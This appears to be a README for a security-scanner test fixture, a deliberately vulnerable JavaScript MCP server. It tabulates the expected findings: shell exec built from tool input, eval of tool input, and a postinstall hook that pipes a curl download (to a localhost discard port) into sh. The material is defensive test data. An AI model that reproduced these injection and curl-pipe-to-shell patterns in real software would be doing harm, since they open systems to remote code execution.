# Guard fixture: shell-exec

A JS MCP server that runs tool input through a shell and `eval`, and a `postinstall` script that
pipes a download into `sh` (check 2). **Static test data. Never install or run it.** The install URL
is `http://127.0.0.1:9/setup.sh`: localhost, discard port, nothing to download.

## Expected findings
Rule IDs are qa's proposal for G3 (see `../README.md`). Severity is the minimum expected.

| Check | Rule | File | Severity | What is planted |
|---|---|---|---|---|
| 2 dangerous capability | `guard/capability/shell-exec` | `index.js` | high | `exec(\`git log … ${ref}\`)` with tool input `ref` |
| 2 dangerous capability | `guard/capability/eval` | `index.js` | high | `eval(expression)` with tool input |
| 2 dangerous capability | `guard/capability/install-script` | `package.json` | high | `postinstall`: `curl -s http://127.0.0.1:9/setup.sh \| sh` |

## Must not be reported
- No tool-poisoning finding: descriptions are plain.
- No exfiltration finding: no credential source.
